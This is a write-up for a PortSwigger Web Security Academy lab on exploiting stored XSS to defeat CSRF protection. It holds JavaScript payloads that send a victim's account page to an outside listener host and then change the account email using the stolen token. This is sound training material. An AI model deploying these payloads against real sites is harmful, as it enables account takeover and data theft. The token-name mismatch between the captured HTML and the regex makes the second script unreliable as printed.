---
title: "XSS to Bypass CSRF Defenses | PortSwigger"
description: >-
  XSS to Bypass CSRF Defenses notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XSS to Bypass CSRF Defenses

### Exploiting XSS to Bypass CSRF Defenses

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/exploiting/lab-perform-CSRF" %}

This lab contains an XSS vulnerability stored in the blog comment feature. The aim is to exploit this vulnerability to steal the CSRF token from a user who consults the comments and then uses it to change the email address of that account. You can connect with the following credentials: `wiener:peter`.

* There is a field on the page to update the email.

<figure><img src="../../.gitbook/assets/image (409).png" alt=""><figcaption></figcaption></figure>

* There is a field on the page to update the email.
* By intercepting the update request the parameters are observed (example):
* `email=test%40jord4n.pro`
* `CSRF=bChKCyNxiyBR5opUEioECjC9Trutjqyg`

<figure><img src="../../.gitbook/assets/image (410).png" alt=""><figcaption></figcaption></figure>

Strategy:

<figure><img src="../../.gitbook/assets/image (411).png" alt=""><figcaption></figcaption></figure>

1. Publish a comment containing a script that, when the page is viewed by the victim, recovers HTML from the account page (`/my-account`) using a synchronous or asynchronous query.
2. Exfil this HTML to a controlled listening server (by encoding in base64 if desired).
3. Recover on the attacking side of the CSRF token and, from a second script executed in the victim context, perform a POST query to `/my-account/change-email` by providing both the new address and the recovered CSRF token — the query will use the victim's session cookie as the script runs in its browser.

Exfiling the source code of the account page to a listening server (encoded in Base64):

```javascript
<script>
    var req = new XMLHttpRequest();
    req.open("GET", "/my-account", false);
    req.send();
    var response = req.responseText;
    var req2 = new XMLHttpRequest();
    req2.open('GET', "https://402aywltdrxv6ewnncppwgdf76dx1npc.oastify.com?response=" + btoa(response));
    req2.send();
</script>
```

<figure><img src="../../.gitbook/assets/image (412).png" alt=""><figcaption></figcaption></figure>

Observed result:

* On our infrastructure listens to two requests containing HTML encoded in base64.

<figure><img src="../../.gitbook/assets/image (413).png" alt=""><figcaption></figcaption></figure>

* After decoding, the HTML contains the account information: user name `administrator`, current email, and token CSRF in a `input` field (e.g. `name="csrfa" value="cmqvVFqntB52GNDWvd7VeQjoiAtHfa8M"` in the example provided).

<figure><img src="../../.gitbook/assets/image (414).png" alt=""><figcaption></figcaption></figure>

```html
<div id=account-content>
    <p>Your username is: administrator</p>
    <p>Your email is: <span id="user-email">admin@normal-user.net</span></p>
        <form class="login-form" name="change-email-form" action="/my-account/change-email" method="POST">
            <label>Email</label>
            <input required type="email" name="email" value="">
            <input required type="hidden" name="csrfa" value="cmqvVFqntB52GNDWvd7VeQjoiAtHfa8M">
            <button class='button' type='submit'> Update email </button>
        </form>
</div>
```

Recovery of the CSRF token from HTML and submission of a change of email (POST):

```javascript
<script>
var req = new XMLHttpRequest();
req.open("GET", "/my-account", false);
req.send();
var response = req.responseText;
var csrf_token = (response.match(/name="csrf" value="(.*?)"/)||[])[1];
var req2 = new XMLHttpRequest();
req2.open('POST', '/my-account/change-email', true);
req2.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
var data = "email=" + encodeURIComponent("pwned@pwned.com") + "&csrf=" + encodeURIComponent(csrf_token);
req2.send(data);
</script>
```
